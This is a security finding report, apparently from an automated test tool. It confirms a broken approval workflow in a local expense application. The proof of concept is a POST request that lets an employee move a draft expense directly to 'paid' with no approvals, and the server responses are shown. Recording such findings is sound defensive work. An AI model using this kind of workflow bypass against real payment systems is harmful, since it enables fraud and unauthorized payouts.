Security finding owasp-004-finding (full report)
Title: Insecure Design: Broken Approval Workflow
Vulnerability class: other
Target: http://127.0.0.1:4004
Endpoint / component: POST /api/expenses/{id}/transition
Severity: medium
Verdict: confirmed
Proof of concept:
  Reproduction: POST http://127.0.0.1:4004/api/expenses/1/transition with header "Authorization: Bearer tok_alice" and JSON body {"to": "paid"} (expense 1 is a draft)
  Observed side effect: WORKFLOW BYPASS CONFIRMED: expense PAID with zero approvals.
  Tool: single-target PoC via GuardedRunner
  Evidence:
    -- Initial state:
    {"id":1,"owner_id":1,"amount":9999,"status":"draft"}
    -- Alice (employee, owner) requests transition draft -> paid directly:
       {"message":"status set to paid","by":"alice@acme.test","role":"employee","expense":{"id":1,"owner_id":1,"amount":9999,"status":"paid"}}
    >>> WORKFLOW BYPASS CONFIRMED: expense PAID with zero approvals.
